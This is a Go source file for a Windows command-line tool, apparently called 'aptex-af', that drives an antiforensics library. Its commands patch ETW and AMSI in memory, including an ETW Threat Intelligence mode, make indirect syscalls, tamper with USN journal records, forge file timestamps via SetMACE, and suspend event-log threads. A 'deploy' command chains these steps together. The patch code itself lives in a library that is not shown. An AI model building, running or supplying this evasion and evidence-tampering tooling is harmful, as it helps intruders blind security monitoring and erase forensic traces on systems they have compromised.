//go:build windows

package main

import (
	"fmt"
	"os"
	"strconv"
	"strings"

	"github.com/Autumn-27/artex/antiforensics"
)

func printUsage() {
	fmt.Fprint(os.Stderr, `aptex-af (windows) — antiforensics deployment CLI

Usage:
  aptex-af deploy [-etw 0|1|2|3] [-provider 0xHEX] [-amsi 6|12|ret]
  aptex-af etw 0|1|2|3 [providerData1]
  aptex-af amsi 6|12|ret
  aptex-af selfcheck
  aptex-af ssn <NtName>
  aptex-af indirect <NtName> [arg ...]     (args parsed with strconv.ParseUint base 0)
  aptex-af usn-file <path> <mftRef>
  aptex-af usn <volumeLetter> <mftRef>
  aptex-af setmace <setmace64.exe> <target> <timestamp>
  aptex-af coda-backup <coda.exe>
  aptex-af coda-restore <coda.exe>
  aptex-af eventlog-suspend | eventlog-resume
`)
}

func parseU64(s string) (uint64, error) {
	return strconv.ParseUint(strings.TrimSpace(s), 0, 64)
}

func run(cmd string, args []string) int {
	switch cmd {
	case "deploy":
		return cmdDeploy(args)
	case "etw":
		return cmdETW(args)
	case "amsi":
		return cmdAMSI(args)
	case "selfcheck":
		r := antiforensics.SelfCheckETW()
		return emit(r, r.Applied)
	case "ssn":
		if len(args) < 1 {
			fmt.Fprintln(os.Stderr, "ssn requires NtName")
			return 2
		}
		ssn, err := antiforensics.ResolveSSN(args[0])
		if err != nil {
			return emit(map[string]any{"name": args[0], "error": err.Error()}, false)
		}
		return emit(map[string]any{"name": args[0], "ssn": fmt.Sprintf("0x%x", ssn)}, true)
	case "indirect":
		if len(args) < 1 {
			fmt.Fprintln(os.Stderr, "indirect requires NtName")
			return 2
		}
		name := args[0]
		vals := make([]uintptr, 0, len(args)-1)
		for _, a := range args[1:] {
			v, err := parseU64(a)
			if err != nil {
				fmt.Fprintf(os.Stderr, "bad arg %q: %v\n", a, err)
				return 2
			}
			vals = append(vals, uintptr(v))
		}
		ssn, _ := antiforensics.ResolveSSN(name)
		ret, err := antiforensics.CallNt(name, vals...)
		if err != nil {
			return emit(map[string]any{"name": name, "error": err.Error()}, false)
		}
		return emit(map[string]any{"name": name, "ssn": fmt.Sprintf("0x%x", ssn), "ret": fmt.Sprintf("0x%x", ret)}, true)
	case "usn-file":
		if len(args) < 2 {
			fmt.Fprintln(os.Stderr, "usn-file requires <path> <mftRef>")
			return 2
		}
		ref, err := parseU64(args[1])
		if err != nil {
			fmt.Fprintln(os.Stderr, err)
			return 2
		}
		r := antiforensics.PatchUSNJournalFile(args[0], ref)
		return emit(r, r.Applied)
	case "usn":
		if len(args) < 2 {
			fmt.Fprintln(os.Stderr, "usn requires <volumeLetter> <mftRef>")
			return 2
		}
		ref, err := parseU64(args[1])
		if err != nil {
			fmt.Fprintln(os.Stderr, err)
			return 2
		}
		r := antiforensics.PatchUSNJournal(args[0], ref)
		return emit(r, r.Applied)
	case "setmace":
		if len(args) < 3 {
			fmt.Fprintln(os.Stderr, "setmace requires <setmace64.exe> <target> <timestamp>")
			return 2
		}
		r := antiforensics.SyncTimestampsSetMACE(args[0], args[1], args[2])
		return emit(r, r.Applied)
	case "coda-backup", "coda-restore":
		if len(args) < 1 {
			fmt.Fprintln(os.Stderr, cmd+" requires <coda.exe>")
			return 2
		}
		var r antiforensics.Result
		if cmd == "coda-backup" {
			r = antiforensics.CodaBackup(args[0])
		} else {
			r = antiforensics.CodaRestore(args[0])
		}
		return emit(r, r.Applied)
	case "eventlog-suspend":
		r := antiforensics.SuspendEventLogThreads()
		return emit(r, r.Applied)
	case "eventlog-resume":
		r := antiforensics.ResumeEventLogThreads()
		return emit(r, r.Applied)
	default:
		printUsage()
		return 2
	}
}

func cmdETW(args []string) int {
	if len(args) < 1 {
		fmt.Fprintln(os.Stderr, "etw requires mode 0|1|2|3")
		return 2
	}
	switch args[0] {
	case "0":
		r := antiforensics.PatchETWMode0()
		return emit(r, r.Applied)
	case "1":
		r := antiforensics.PatchETWMode1()
		return emit(r, r.Applied)
	case "2":
		r := antiforensics.PatchETWMode2()
		return emit(r, r.Applied)
	case "3":
		provider := uint32(antiforensics.ThreatIntelligenceProviderData1)
		if len(args) > 1 {
			v, err := parseU64(args[1])
			if err != nil {
				fmt.Fprintln(os.Stderr, err)
				return 2
			}
			provider = uint32(v)
		}
		r := antiforensics.PatchETWMode3(provider)
		return emit(r, r.Applied)
	default:
		fmt.Fprintln(os.Stderr, "etw mode must be 0|1|2|3")
		return 2
	}
}

func cmdAMSI(args []string) int {
	mode := "6"
	if len(args) > 0 {
		mode = args[0]
	}
	switch mode {
	case "6":
		r := antiforensics.PatchAMSI()
		return emit(r, r.Applied)
	case "12":
		r := antiforensics.PatchAMSI12()
		return emit(r, r.Applied)
	case "ret":
		r := antiforensics.PatchAMSIRet()
		return emit(r, r.Applied)
	default:
		fmt.Fprintln(os.Stderr, "amsi mode must be 6|12|ret")
		return 2
	}
}

func cmdDeploy(args []string) int {
	etwMode := "0"
	amsiMode := "12"
	provider := uint32(antiforensics.ThreatIntelligenceProviderData1)
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "-etw":
			if i+1 >= len(args) {
				fmt.Fprintln(os.Stderr, "-etw requires a value")
				return 2
			}
			etwMode = args[i+1]
			i++
		case "-amsi":
			if i+1 >= len(args) {
				fmt.Fprintln(os.Stderr, "-amsi requires a value")
				return 2
			}
			amsiMode = args[i+1]
			i++
		case "-provider":
			if i+1 >= len(args) {
				fmt.Fprintln(os.Stderr, "-provider requires a value")
				return 2
			}
			v, err := parseU64(args[i+1])
			if err != nil {
				fmt.Fprintln(os.Stderr, err)
				return 2
			}
			provider = uint32(v)
			i++
		default:
			fmt.Fprintf(os.Stderr, "unknown flag %q\n", args[i])
			return 2
		}
	}

	results := make([]antiforensics.Result, 0, 4)
	allOK := true

	// 1) indirect syscall readiness: NtClose(0) must yield STATUS_INVALID_HANDLE.
	ssn, serr := antiforensics.ResolveSSN("NtClose")
	if serr != nil {
		results = append(results, antiforensics.Result{Technique: "IndirectSyscall", Applied: false, Detail: serr.Error()})
		allOK = false
	} else {
		ret, cerr := antiforensics.CallNt("NtClose", 0)
		ok := cerr == nil && ret == 0xC0000008
		results = append(results, antiforensics.Result{
			Technique: "IndirectSyscall", Mode: "NtClose", Applied: ok,
			Detail: fmt.Sprintf("ssn=0x%x ret=0x%x err=%v", ssn, ret, cerr),
		})
		if !ok {
			allOK = false
		}
	}

	// 2) ETW entry configuration.
	var etw antiforensics.Result
	switch etwMode {
	case "0":
		etw = antiforensics.PatchETWMode0()
	case "1":
		etw = antiforensics.PatchETWMode1()
	case "2":
		etw = antiforensics.PatchETWMode2()
	case "3":
		etw = antiforensics.PatchETWMode3(provider)
	default:
		fmt.Fprintln(os.Stderr, "-etw must be 0|1|2|3")
		return 2
	}
	results = append(results, etw)
	if !etw.Applied {
		allOK = false
	}

	// 3) AMSI entry configuration.
	var amsi antiforensics.Result
	switch amsiMode {
	case "6":
		amsi = antiforensics.PatchAMSI()
	case "12":
		amsi = antiforensics.PatchAMSI12()
	case "ret":
		amsi = antiforensics.PatchAMSIRet()
	default:
		fmt.Fprintln(os.Stderr, "-amsi must be 6|12|ret")
		return 2
	}
	results = append(results, amsi)
	if !amsi.Applied {
		allOK = false
	}

	// 4) self-check. Mode 3 unhooks itself on the first non-matching call,
	// so only modes 0/1 are self-checked here.
	if etwMode == "0" || etwMode == "1" {
		sc := antiforensics.SelfCheckETW()
		results = append(results, sc)
		if !sc.Applied {
			allOK = false
		}
	} else {
		results = append(results, antiforensics.Result{
			Technique: "ETW-SelfCheck", Applied: true,
			Detail: "skipped: mode " + etwMode + " does not return 0 for a null-register EtwEventWrite",
		})
	}

	return emit(results, allOK)
}
